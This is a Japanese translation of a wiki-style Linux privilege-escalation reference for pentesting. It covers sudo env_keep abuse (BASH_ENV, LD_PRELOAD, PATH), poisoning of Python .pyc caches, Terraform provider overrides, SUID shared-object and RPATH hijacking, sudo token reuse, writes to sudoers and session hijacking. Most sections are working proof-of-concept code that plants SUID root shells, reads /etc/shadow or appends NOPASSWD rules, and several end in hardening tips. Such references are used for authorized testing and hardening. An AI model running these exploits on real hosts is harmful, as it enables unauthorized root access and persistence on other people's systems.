特権スクリプトを調べられる場合は、インポートされるモジュールとそのキャッシュパスを特定します。<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

悪用の手順：

1. sudoで実行が許可されたスクリプトを一度実行し、正規のキャッシュファイルがまだ存在しなければ、Pythonに作成させます。
2. 正規の`.pyc`から先頭の16バイトを読み取り、汚染したファイルで再利用します。
3. ペイロードのコードオブジェクトをコンパイルして`marshal.dumps(...)`に渡し、元のキャッシュファイルを削除します。その後、元のヘッダーと悪意のあるバイトコードを組み合わせて再作成します。
4. sudoで許可されたスクリプトを再実行し、インポートによってペイロードをrootとして実行します。

重要な注意事項：

- 元のヘッダーを再利用することが重要です。Pythonはバイトコード本体がソースと本当に一致するかではなく、キャッシュのメタデータをソースファイルと照合するためです。
- これは、ソースファイルがroot所有で書き込み不可でも、格納先の`__pycache__`ディレクトリには書き込み可能な場合に特に有効です。
- `PYTHONDONTWRITEBYTECODE=1`と`python -B`は、Pythonが新しい`.pyc`ファイルを書き込むのを防ぎますが、攻撃者に置き換えられた既存の有効なキャッシュを読み込むことまでは**防ぎません**。重要な境界は、権限の低いユーザーが、特権付きのインポートで受け入れられるキャッシュを置き換えられるかどうかです。Pythonは、キャッシュされたバイトコードを読み込む前に、タイムスタンプ／サイズまたはハッシュのメタデータを確認します。[Pythonのインポートに関するリファレンス](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation)と[コマンドラインのドキュメント](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE)を参照してください。

最小限の概念実証の構成：

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- 特権付きPythonのインポートパスにあるディレクトリ（`__pycache__`を含む）を、権限の低いユーザーが書き込み可能でないことを確認します。
- 既存の`.pyc`ファイルも含め、キャッシュディレクトリの所有者と権限を監査します。バイトコードの書き込みを無効にすれば、新たなキャッシュの作成を減らせますが、置き換え可能な既存キャッシュを無害化することはできません。
- 書き込み可能なローカルPythonモジュールやキャッシュディレクトリは、rootが実行する書き込み可能なシェルスクリプトや共有ライブラリと同様に扱ってください。

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>sudoのenv_keepで保持されたBASH_ENV → rootシェル

sudoersで`BASH_ENV`が保持されている場合（例：`Defaults env_keep+="ENV BASH_ENV"`）、許可されたコマンドの実行時に、Bashの非対話型起動動作を利用してrootとして任意のコードを実行できます。<sup>[[24]](#references)</sup>

- 動作する理由：非対話型シェルでは、Bashは対象スクリプトを実行する前に`$BASH_ENV`を評価し、そのファイルを読み込みます。多くのsudoルールでは、スクリプトやシェルラッパーの実行が許可されています。sudoによって`BASH_ENV`が保持される場合、そのファイルはroot権限で読み込まれます。<sup>[[23]](#references)</sup>

- Requirements:
  - 実行可能なsudoルール（非対話的に`/bin/bash`を起動する対象、または任意のbashスクリプト）。
  - `BASH_ENV`が`env_keep`に含まれている（`sudo -l`で確認）。

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - `BASH_ENV`（および`ENV`）を`env_keep`から削除し、`env_reset`を優先します。
  - sudoで許可するコマンドにシェルラッパーを使わず、最小限のバイナリを使用します。
  - 保持された環境変数が使われた場合に備え、sudoのI/Oログ記録とアラートを検討してください。

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>HOMEが保持された状態でsudo経由でTerraformを実行（!env_reset）

sudoで、より高い権限のユーザーとしてTerraformの実行が許可されている場合、`!env_reset`は、そのルールで実際にどの環境変数が引き継がれるかを確認する手掛かりになります。呼び出し元が書き込み可能な`.terraformrc`または`terraform.rc`を有効なCLI設定として扱う前に、実効的な`HOME`または`TF_CLI_CONFIG_FILE`を確認してください。`provider_installation.dev_overrides`のエントリが意味を持つのは、固定されたTerraformコマンドがそのプロバイダーを読み込み、かつ呼び出し元が選択されたディレクトリにその実行ファイルを配置できる場合に限られます。<sup>[[25]](#references)</sup>

- 必要なプロバイダーの参照先を、書き込み可能なディレクトリに設定し、そのプロバイダー名を付けた悪意あるプラグイン（例: `terraform-provider-examples`）を配置します:

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

TerraformはGoプラグインのハンドシェイクに失敗しますが、終了する前にペイロードをroot権限で実行し、SUIDシェルを残します。

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VARによる上書き + シンボリックリンク検証の回避

Terraformの変数は、特定のsudoルールで保持されている場合、`TF_VAR_<name>`環境変数を介して指定できます。ソースのシンボリックリンクを介した**読み取り**には、リンクをたどり、保護されたデータを呼び出し元が読み取り可能な宛先にコピーするプロバイダーも必要です。宛先のシンボリックリンクを介した**書き込み**には別途、呼び出し元が制御できる宛先エントリーと、書き込み時にそれをたどる特権プロバイダーが必要です。後続のスケジュール済みジョブは、起こり得る影響の一例にすぎません。どちらの経路も試す前に、`.tf`ファイル、選択中のCLI設定、パスの所有権とともに、正確なsudo許可設定を`sudo -l`、`stat`、`readlink`などの読み取り専用コマンドで確認してください。`strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`などの弱い字句的検証では、シンボリックリンクは解決されません:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraformはシンボリックリンクを解決し、実際の`/root/root.txt`を攻撃者が読み取り可能な宛先にコピーします。同じ方法で、宛先のシンボリックリンクをあらかじめ作成すれば、特権パスへの**書き込み**にも利用できます（例: プロバイダーの宛先パスが`/etc/cron.d/`内を指すようにする）。

### requiretty / !requiretty

一部の古いディストリビューションでは、sudoに`requiretty`を設定し、対話型TTYからのみ実行できるようにすることがあります。`!requiretty`が設定されている場合（またはこのオプションがない場合）、リバースシェル、cronジョブ、スクリプトなどの非対話型コンテキストからsudoを実行できます。

```bash
Defaults !requiretty
```

これは単独で直接的な脆弱性になるものではありませんが、フルPTYを必要とせずにsudoルールを悪用できる状況を広げます。

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudoのenv_keep+=PATH / 安全でないsecure_path → PATHハイジャック

`sudo -l`に`env_keep+=PATH`、または攻撃者が書き込み可能なエントリー（例: `/home/<user>/bin`）を含む`secure_path`が表示される場合、sudoで許可された対象内の、絶対パスで指定されていない外部コマンドは、別のコマンドに置き換えられる可能性があります。<sup>[[3]](#references)</sup>有効な`secure_path`が設定されていない場合も、**その場合**、コマンドのsudo環境が呼び出し元の制御する 呼び出し元が制御する`PATH`を確認してください。設定がないだけでは、PATHが保持されている証拠にはなりません。許可されたスクリプトは実行せずに読み取り、RunAsと引数のルール、実効コマンド検索パス、さらにコマンド名を含む、より優先順位が高く書き込みと探索が可能なディレクトリを正確に確認してください。認証、`NOEXEC`、シェルの組み込みコマンド、絶対パスで指定されたコマンドによって結果が変わる場合があります。

- 要件: 絶対パスを指定せずにコマンド（`free`、`df`、`ps`など）を呼び出すスクリプトまたはバイナリを実行するsudoルール（多くの場合`NOPASSWD`）と、最初に検索される書き込み可能なPATHエントリー。

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>sudo実行時のパスを利用した回避
他のファイルを読み取るには**ジャンプ**するか、**シンボリックリンク**を使います。たとえば、sudoersファイルに次のように記述します: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

**ワイルドカード**を使う場合（\*）、さらに簡単です:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**対策**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>コマンドパスを指定しないSudoコマンド/SUIDバイナリ

**sudo権限**が単一のコマンドに与えられており、**パスを指定していない**場合：_hacker10 ALL= (root) less_ PATH変数を変更することで悪用できます

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

この手法は、**suid** バイナリが **パスを指定せずに別のコマンドを実行する場合（必ず** _**strings**_ **で不審な SUID バイナリの内容を確認してください）** にも利用できます。

[実行用ペイロードの例。](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>コマンドのパスを指定するSUIDバイナリ

**suid**バイナリが**パスを指定して別のコマンドを実行する**場合は、suidファイルが呼び出すコマンド名で**関数をエクスポート**してみてください。

たとえば、suidバイナリが _**/usr/sbin/service apache2 start**_ を呼び出す場合は、関数を作成してエクスポートします：

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

その後、suidバイナリを呼び出すと、この関数が実行されます

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>カスタムSUIDコピーラッパー

ソースパスと宛先パスを受け取るroot所有のSUIDユーティリティは、2つの異なる信頼境界を越える可能性があります。どちらかの引数からシェルコマンドを組み立てる場合（たとえば、組み立てた`cp`コマンドを`system()`に渡す場合）、シェルのメタ文字によって、実効権限で別のコマンドが実行される可能性があります。シェルを介さずに`cp`を安全に実行している場合でも、宛先に制限がなければ、`/etc/passwd`などのファイルに対して任意の特権書き込みが可能になることがあります。ラッパーの引数処理、実効UIDの動作、宛先の制限、コピーされるファイルの内容を呼び出し元が制御できるかを確認してください。一般的な`cp`のエラーやSUIDビットだけでは、どちらの経路も実証されたことにはなりません。手動テストの前に、バイナリと権限を受動的に調査してください。

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>SUIDラッパーによって実行される書き込み可能なスクリプト

カスタムアプリでよくある設定ミスは、root所有のSUIDバイナリラッパーがスクリプトを実行する一方で、そのスクリプト自体は低権限ユーザーが書き込み可能になっていることです。

典型的なパターン：

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

`/usr/local/bin/backup.sh`が書き込み可能であれば、ペイロードコマンドを追記してからSUIDラッパーを実行できます：

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

簡単な確認：

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

この攻撃経路は、`/usr/local/bin`に置かれた「メンテナンス」／「バックアップ」用ラッパーで特によく見られます。

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOADと**LD_LIBRARY_PATH**

**LD_PRELOAD**環境変数は、標準Cライブラリ（`libc.so`）を含む他のすべてのライブラリより先に、ローダーが読み込む共有ライブラリ（.soファイル）を1つ以上指定するために使われます。この処理はライブラリのプリロードと呼ばれます。

ただし、システムのセキュリティを維持し、この機能の悪用を防ぐため、特に**suid/sgid**実行ファイルに対して、システムは特定の条件を適用します：

- 実ユーザーID（_ruid_）と実効ユーザーID（_euid_）が一致しない実行ファイルでは、ローダーは**LD_PRELOAD**を無視します。
- suid/sgid実行ファイルでは、標準パスにあり、かつsuid/sgidが設定されたライブラリのみがプリロードされます。

`sudo`でコマンドを実行でき、`sudo -l`の出力に「**env_keep+=LD_PRELOAD**」という記述が含まれている場合、権限昇格が発生する可能性があります。この設定では、**LD_PRELOAD**環境変数が保持され、`sudo`でコマンドを実行した場合でも認識されるため、任意のコードが昇格した権限で実行されるおそれがあります。<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

**/tmp/pe.c**として保存します

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

次に、以下を使って**コンパイルします** ]:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

最後に、以下を実行して**権限を昇格します** ]

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> 攻撃者が**LD_LIBRARY_PATH**環境変数を制御できる場合も、同様の権限昇格を悪用できます。これは、ライブラリの検索先となるパスを攻撃者が制御できるためです。

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUIDバイナリ – .soインジェクション

通常とは異なるように見える**SUID**権限付きバイナリを見つけた場合、**.so**ファイルが正しく読み込まれているか確認することをおすすめします。次のコマンドを実行して確認できます。<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

たとえば、_"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (そのようなファイルやディレクトリはありません)"_ のようなエラーが発生した場合、悪用される可能性があります。

これを悪用するには、たとえば _"/path/to/.config/libcalc.c"_ というCファイルを作成し、次のコードを記述します。

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

このコードをコンパイルして実行すると、ファイルの権限を操作し、昇格した権限でシェルを起動して、権限を昇格させます。

上記のCファイルを、次のように共有オブジェクト（.so）ファイルへコンパイルします。

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

最後に、影響を受けるSUIDバイナリを実行するとエクスプロイトが発動し、システムが侵害される可能性があります。

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>共有オブジェクトの乗っ取り

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

書き込み可能なフォルダーからライブラリを読み込むSUIDバイナリが見つかったので、そのフォルダーに必要な名前でライブラリを作成しましょう。

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

次のようなエラーが表示された場合

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

生成したライブラリに`a_function_name`という関数が必要だという意味です。

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io)は、攻撃者が悪用してローカルのセキュリティ制限を回避できるUnixバイナリをまとめたリストです。[**GTFOArgs**](https://gtfoargs.github.io/)は同様のリストですが、コマンドに**引数のみを注入できる**場合を対象としています。

このプロジェクトでは、制限付きシェルからの脱出、権限昇格や昇格した権限の維持、ファイル転送、バインドシェルやリバースシェルの起動など、その他の侵入後の作業に悪用できるUnixバイナリの正規の機能を収集しています。

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

`sudo -l`を実行できる場合は、[**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo)を使って、sudoルールの悪用方法が見つかるかどうかを確認できます。

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Sudoトークンの再利用

**sudoアクセス**はあるもののパスワードがわからない場合は、**sudoコマンドの実行を待ち、その後セッショントークンを乗っ取る**ことで権限を昇格できます。<sup>[[18]](#references)</sup>

権限昇格の要件：

- ユーザー「_sampleuser_」として、すでにシェルを取得していること
- 「_sampleuser_」が、**`sudo`を使用して**、**過去15分以内**に何かを実行していること（デフォルトでは、パスワードを入力せずに`sudo`を使用できるトークンの有効期間です）
- `cat /proc/sys/kernel/yama/ptrace_scope`の値が0であること
- `gdb`を利用できること（アップロードできれば利用可能です）

（`ptrace_scope`は、`echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope`を実行するか、`/etc/sysctl.d/10-ptrace.conf`を変更して`kernel.yama.ptrace_scope = 0`を設定すると、一時的または恒久的に有効化できます）

これらの要件をすべて満たしている場合、**次の方法で権限を昇格できます：** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **最初のエクスプロイト**（`exploit.sh`）は、_/tmp_ に`activate_sudo_token`バイナリを作成します。これを使って、**自分のセッションでsudoトークンを有効化**できます（自動的にrootシェルが得られるわけではありません。`sudo su`を実行してください）：

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **2つ目のエクスプロイト**（`exploit_v2.sh`）は、_/tmp_ に**root所有でsetuidが設定された**shシェルを作成します

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **3つ目のエクスプロイト**（`exploit_v3.sh`）は、**sudoersファイルを作成**し、**sudoトークンを無期限にして、すべてのユーザーがsudoを使えるようにします**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<ユーザー名>

フォルダーまたはその中に作成されたファイルのいずれかに**書き込み権限**がある場合、[**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools)バイナリを使って、**ユーザーとPIDを指定してsudoトークンを作成**できます。\
たとえば、_/var/run/sudo/ts/sampleuser_ ファイルを上書きでき、そのユーザーとしてPID 1234のシェルを使用している場合、パスワードを知らなくても、次の操作で**sudo権限を取得**できます：

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### <span class="translation-source-anchor" id="etcsudoers-etcsudoersd"></span>/etc/sudoers、/etc/sudoers.d

`/etc/sudoers`ファイルと`/etc/sudoers.d`内のファイルでは、誰が`sudo`を使えるか、またその使い方を設定します。これらのファイルは、**デフォルトではrootユーザーとrootグループのみが読み取れます**。\
**このファイルを** **読み取る**ことができれば、**興味深い情報を入手**できる可能性があり、いずれかのファイルに**書き込む**ことができれば、**権限を昇格**できます。

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

書き込みが可能な場合、この権限を悪用できます

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

これらの権限を悪用する別の方法：

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

OpenBSDの`doas`など、`sudo`バイナリの代替手段もあります。`/etc/doas.conf`の設定を確認してください

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

`doas`でエディターやインタープリターが許可されている場合は、GTFOBins形式のエスケープ方法を確認してください：

```bash
doas vim
:!/bin/sh
```

元の Python ベースの `dstat` に対する、root 権限で実行可能な `doas` ルールについても、プラグインパスを確認する価値があります。その[マニュアル](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1)と[ソースコード](https://github.com/dstat-real/dstat/blob/master/dstat)には、`dstat_*.py` プラグインの配置場所として、`/usr/share/dstat/` と `/usr/local/share/dstat/` が記載されています。現在のユーザーが、インストール済みビルドで実際に使われている場所に書き込みと検索を行える場合、選択したプラグインは `doas` の RunAs ID で実行される可能性があります。有効なルール、そのビルドでのプラグイン検索方法、ディレクトリと親ディレクトリの権限または ACL、呼び出し元がプラグインを選択できるかどうかを確認してください。`dstat` のルールや書き込み可能なディレクトリだけでは、あくまで手掛かりにすぎません。ほかの `dstat` 実装では、異なるプラグインシステムが使われる場合があります。プラグインを読み込まずに、メタデータを受動的に調査してください。

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo の乗っ取り

ある**ユーザーが通常、マシンに接続して `sudo` を使い**権限を昇格させていると分かっており、そのユーザーのコンテキストでシェルを取得できた場合、**新しい sudo 実行ファイルを作成**して、ユーザーのコマンドを実行する前に、root として自分のコードを実行させることができます。次に、ユーザーのコンテキストの **$PATH を変更**します（たとえば、.bash_profile に新しいパスを追加します）。そうすると、ユーザーが sudo を実行したときに、自分の sudo 実行ファイルが実行されます。

ユーザーが別のシェル（bash 以外）を使っている場合は、新しいパスを追加するために別のファイルを変更する必要があります。たとえば、[sudo-piggyback](https://github.com/APTy/sudo-piggyback) は `~/.bashrc`、`~/.zshrc`、`~/.bash_profile` を変更します。別の例は [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py) にあります。

または、次のようなものを実行します。

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>共有ライブラリ

### ld.so

`/etc/ld.so.conf` ファイルには、**読み込まれる設定ファイルの場所**が示されています。通常、このファイルには次のパスが記載されています。`include /etc/ld.so.conf.d/*.conf`

つまり、`/etc/ld.so.conf.d/*.conf` の設定ファイルが読み込まれます。この設定ファイルは、**ライブラリ**が**検索**される**他のフォルダーを指します**。たとえば、`/etc/ld.so.conf.d/libc.conf` の内容は `/usr/local/lib` です。**これは、システムが `/usr/local/lib` 内でライブラリを検索することを意味します**。

何らかの理由で、`/etc/ld.so.conf`、`/etc/ld.so.conf.d/`、`/etc/ld.so.conf.d/` 内の任意のファイル、または `/etc/ld.so.conf.d/*.conf` 内の設定ファイルが示す任意のフォルダーに**ユーザーの書き込み権限**がある場合、権限を昇格できる可能性があります。\
次のページで、**この設定ミスを悪用する方法**を確認してください。


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

ライブラリを `/var/tmp/flag15/` にコピーすると、`RPATH` 変数で指定されているため、この場所にあるプログラムによって使用されます。

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

次に、`/var/tmp` に悪意のあるライブラリを作成します。`gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>ケイパビリティ

Linux ケーパビリティは、利用可能な root 権限の**一部をプロセスに与えます**。これにより、root の**権限が、より小さく個別の単位に分割されます**。これらの単位は、それぞれ個別にプロセスへ付与できます。このように権限全体を縮小することで、悪用されるリスクを減らせます。\
ケーパビリティとその悪用方法について**詳しくはこちらをご覧ください**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>ディレクトリのアクセス権

ディレクトリの **「実行」ビット**は、対象ユーザーがフォルダーに「**cd**」で移動できることを意味します。\
**「読み取り」** ビットは、ユーザーが**ファイル**を**一覧表示**できることを意味し、**「書き込み」** ビットは、ユーザーがファイルを**削除**し、新しい**ファイル**を**作成**できることを意味します。

## <span class="translation-source-anchor" id="acls"></span>ACL

アクセス制御リスト（ACL）は、任意アクセス制御による権限の第2層を構成し、**従来の ugo/rwx 権限を上書きできます**。これらの権限により、所有者でもグループのメンバーでもない特定のユーザーに権限を許可または拒否でき、ファイルやディレクトリへのアクセスをより細かく制御できます。このレベルの**粒度により、アクセス管理をより正確に行えます**。詳しくは[**こちら**](https://linuxconfig.org/how-to-manage-acls-on-linux)をご覧ください。<sup>[[19]](#references)</sup>

ユーザー「kali」にファイルの読み取りおよび書き込み権限を**付与**します:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

特定の ACL が設定されたファイルをシステムから**取得**します:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoers の追加設定ファイルに潜む ACL バックドア

よくある設定ミスは、`/etc/sudoers.d/`内の root 所有ファイルのモードが`440`であるにもかかわらず、ACL を通じて権限の低いユーザーに書き込みアクセスを許可していることです。

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

`user:alice:rw-`のような設定があれば、そのユーザーは制限的なモードビットにもかかわらず、sudo ルールを追記できます:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

これは影響の大きい ACL による永続化／権限昇格の経路です。`ls -l`だけの確認では見落としやすいためです。

## <span class="translation-source-anchor" id="open-shell-sessions"></span>開いているシェルセッション

ユーザーをまたいだ GNU Screen へのアクセスは、バージョンだけでなく、**実行中のセッションの設定と ACL**によって決まります。[GNU Screen のドキュメント](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html)によると、マルチユーザーサポートを有効にしてビルドする必要があります。`multiuser on`と`acladd`、または適切な`aclchg`による許可設定があれば、別のユーザーがセッションに接続できます。ユーザーをまたぐセッションの検索には、[マニュアルに記載されている setuid-root も必要です](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html)。root 所有のソケットが見えることや、SUID の`screen`バイナリが存在することだけでは、接続可能な root シェルがあるとは限りません。ライブセッションがマルチユーザーであること、現在のユーザーに実効的な入力／コマンド権限があること、そしてそのセッション内のシェルが特権所有者として実行されていることを確認してから、権限昇格として扱ってください。

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>screen セッションの乗っ取り

**screen セッションを一覧表示**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![screen セッションの乗っ取り - ソケットの場所（システムによっては、一方が他方のシンボリックリンクとして公開されます）：ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**セッションに接続**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux セッションの乗っ取り

これは**古い tmux バージョン**で問題となっていました。非特権ユーザーとして、root が作成した tmux（v2.1）セッションを乗っ取ることはできませんでした。

**tmux セッションを一覧表示**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![ソケットの場所（システムによっては、一方が他方のシンボリックリンクとして公開されます）- tmux セッションの乗っ取り：tmux -S /tmp/dev sess ls そのソケットを使って一覧表示します。同じソケットで tmux セッションを開始できます...](<../../images/image (837).png>)

